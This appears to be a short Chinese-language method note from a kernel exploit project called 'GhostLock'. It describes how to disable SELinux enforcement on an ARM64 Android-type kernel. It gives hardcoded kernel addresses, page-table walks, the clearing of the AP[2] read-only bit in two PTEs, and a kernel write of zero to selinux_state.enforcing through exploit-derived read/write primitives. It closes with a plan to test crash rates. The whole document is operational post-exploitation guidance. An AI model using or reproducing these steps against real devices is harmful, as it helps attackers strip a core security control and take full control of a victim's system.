# selinux-pre —— permissive 置位方法与稳定性验证

## 方法（提取自 `final/ghostlock_y76s.c` 的 `KS_PERM` 块，见 perm_block.c）

1. `g1 = br_bid_k(0xffffff8009d018b0 + slide, 4)` —— 读页表根（内核基址派生）。
2. `va = 0xffffff8009d02af8 + slide` —— `selinux_state.enforcing` 的地址。
3. `pgwalk_pte(va, g1, &pte_i)` → 取 PTE 物理帧 `ph = pte_i & 0x0000FFFFFFFFF000`；
   `linva = ph + 0xffffffc000000000 - g1`（线性映射别名）。
4. `pgwalk_pte(linva, g1, &pte_l)` → 线性别名的 PTE。
5. **清 AP[2]（bit7）**：`n1 = pte_i & ~(1<<7)`、`n2 = pte_l & ~(1<<7)`，用 `br_kwrite` 写回两个 PTE → 页面可写（原只读）。
6. `uint32_t z=0; br_kwrite(linva + (va & 0xFFF), &z, 4)` → **enforcing = 0**。
7. 读 `/sys/fs/selinux/enforce` → 应显示 `0`（`FINM perm enforce now='0'`）。

## 依赖
- 需要先用 GhostLock 链拿到 **bridge**（`br_kwrite`/`br_bid_k`，假 fops + CS 线程 + 窗口）；
  所以本方法不能脱离 exploit 独立运行——最小可跑单位是 `ghostlock_y76s` + `KS_PERM=1`。

## 稳定性验证
- 跑 `KS_PERM=1` 多轮，统计 `FINM perm ok` 出现率、崩溃（panic/restart）率、以及 `enforce now='0'`。
- 记录：sel.log 的 `FINM perm` 行 + `getenforce`。 
